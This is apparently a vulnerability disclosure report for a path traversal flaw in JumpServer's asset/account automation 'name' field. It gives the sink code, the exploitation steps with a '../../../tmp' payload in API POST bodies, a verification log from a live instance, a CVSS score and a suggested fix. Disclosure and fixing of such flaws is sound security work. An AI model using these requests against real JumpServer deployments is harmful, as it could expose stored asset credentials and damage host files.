# JumpServer — Asset/Account Automation Task `name` Path Traversal (Arbitrary Directory Creation / Credential-File Write Outside ANSIBLE_DIR)

## Summary

| Field | Value |
|-------|-------|
| Product | JumpServer (open-source Privileged Access Management / bastion host) |
| Vendor repository | https://github.com/jumpserver/jumpserver |
| Vulnerability type | CWE-22 (Path Traversal) |
| Component | `apps/assets/automations/base/manager.py` (`prepare_runtime_dir`) |
| Affected versions | v3.0.0 (introduced 2023-02-22, commit `33f6c5b2`) through **v4.10.16** (latest) |
| Fixed version | Not fixed as of v4.10.16 |
| Privileges required | Low — any org user granted an asset/account automation add-permission (e.g. `accounts.add_gatheraccountsautomation`); not superuser/staff |
| Verification | Dynamically verified on `jumpserver/jms_all:v4.10.16`: a non-superuser POSTed `name="../../../../../../tmp/jms_v005_<ts>"` to the (non-license-gated) gather-account-automations endpoint (HTTP 201, name stored verbatim); executing it created that directory under `/tmp`, outside `ANSIBLE_DIR`. |

## Vulnerability Description

`BaseAutomation.name` is not path-sanitized — `validate_name` only enforces uniqueness. The name is carried into `execution.snapshot["name"]` and then into `prepare_runtime_dir()`:

```python
task_name = self.execution.snapshot["name"]
dir_name = "{}_{}".format(task_name.replace(" ", "_"), self.execution.id)
path = os.path.join(ansible_dir, "automations", type, dir_name, ts)
os.makedirs(path, exist_ok=True, mode=0o755)
```

Only spaces are replaced; `../` sequences and absolute paths are not blocked, so the run directory escapes `ANSIBLE_DIR` (`/opt/jumpserver/data/share/ansible`). The runner then writes the automation's files there — `main.yml`, the **inventory `hosts.json`** (which contains the target assets' connection credentials in a real run), env vars, and pid — and removes the directory afterward, giving an arbitrary directory-create + credential-file-write + delete primitive.

## Impact

A low-privileged automation user writes credential-bearing runner files (and creates/removes directories) at an attacker-chosen path outside the sandbox — disclosure of asset connection secrets to a controlled location plus an integrity/availability primitive over arbitrary writable paths on the JumpServer host/container.

## GitHub Address

https://github.com/jumpserver/jumpserver

## Affected Version Range

v3.0.0 – v4.10.16 (latest). The unsanitized `prepare_runtime_dir` join is present on the current release.

## CVSS 3.1

**Base score: 7.1 (High)**
`CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:H/A:H`

Rationale: network-reachable, low complexity, requires a low-privilege automation add-permission (`PR:L`), no interaction; arbitrary-path directory create/write/delete affects integrity and availability. (Reading back the escaped credential inventory adds confidentiality impact where the attacker controls the destination path.)

## Exploitation Conditions

- The attacker holds an asset/account automation add-permission (e.g. `accounts.add_gatheraccountsautomation` + `...add_gatheraccountsexecution`), commonly delegated to ops/asset-management roles. Not superuser.
- The change-secret-automations endpoint is XPACK/license-gated; the **gather-account-automations** endpoint reaches the same sink and is not license-gated (used for verification on standard installs).

## Exploitation Steps

1. Authenticate as the low-priv automation user (web session or AccessKey).
2. `POST /api/v1/accounts/gather-account-automations/` with body `{"name":"../../../../../../tmp/jms_poc","is_periodic":false,"is_sync_account":false,"check_risk":false,"assets":["<asset uuid>"]}` → HTTP 201, `name` stored verbatim.
3. `POST /api/v1/accounts/gather-account-executions/` (execute) → `prepare_runtime_dir()` creates the run directory (and writes inventory files) under `/tmp/jms_poc...`, outside `ANSIBLE_DIR`.

## SINK

`apps/assets/automations/base/manager.py` — `prepare_runtime_dir` joins the unsanitized `name`:
```python
def prepare_runtime_dir(self):
    task_name = self.execution.snapshot["name"]                       # user-controlled, unsanitized
    dir_name = "{}_{}".format(task_name.replace(" ", "_"), self.execution.id)
    path = os.path.join(settings.ANSIBLE_DIR, "automations", self.__class__.method_type(),
                        dir_name, timezone.now().strftime("%Y%m%d_%H%M%S"))
    os.makedirs(path, exist_ok=True, mode=0o755)                      # ../ escapes ANSIBLE_DIR
    return path
```

## SOURCE

The automation `name` field in the HTTP request body — `POST /api/v1/accounts/gather-account-automations/` (and other automation create endpoints). `validate_name` (`apps/accounts/serializers/automations/base.py`) checks only uniqueness, no path-traversal validation; the value is persisted into the execution snapshot and consumed by `prepare_runtime_dir`.

## Call Stack

```
POST /api/v1/accounts/gather-account-automations/  {"name":"../../../../tmp/jms_poc", ...}
  └─ serializer.save()  (name unsanitized)                     apps/accounts/serializers/automations/base.py
POST /api/v1/accounts/gather-account-executions/  (execute)
  └─ BaseAutomation.execute() -> AutomationExecution(snapshot={"name": ...}) -> execution.start()
       └─ BaseManager.runtime_dir -> prepare_runtime_dir()      apps/assets/automations/base/manager.py
            └─ os.path.join(ANSIBLE_DIR, ..., name, ...) -> os.makedirs()   ← escapes ANSIBLE_DIR
```

## Dynamic Verification (real instance)

Official `jumpserver/jms_all:v4.10.16` (unlicensed). Attacker = `pathtrav`, `is_superuser=False`, `is_staff=False`, org role with `accounts.add_gatheraccountsautomation` + `...add_gatheraccountsexecution`, via AccessKey:

```
POST /api/v1/accounts/gather-account-automations/  {"name":"../../../../../../tmp/jms_v005_1785346908", "assets":["6f1d3020-..."], ...}
  -> HTTP 201  {"name":"../../../../../../tmp/jms_v005_1785346908","id":"f2bb024f-..."}   (name stored verbatim)
POST /api/v1/accounts/gather-account-executions/  -> execution started
=> a directory jms_v005_1785346908_* was created under /tmp, outside ANSIBLE_DIR.
```
(The change-secret-automations endpoint returns 403 due to `IsValidLicense` (XPACK), not RBAC — confirmed by an admin AccessKey getting the same 403 — so the equivalent non-licensed gather endpoint was used, hitting the identical sink.)

## PoC

`poc_09_automation_name_path_traversal.py` (standalone; AccessKey auth; needs a referenceable asset UUID).

## Suggested Fix

1. Validate/sanitize automation `name` (reject `/`, `\`, `..`, absolute paths; or slugify) in `validate_name`.
2. In `prepare_runtime_dir`, build the run directory solely from the server-generated execution UUID under `ANSIBLE_DIR`, and assert the resolved real path stays within `ANSIBLE_DIR`.
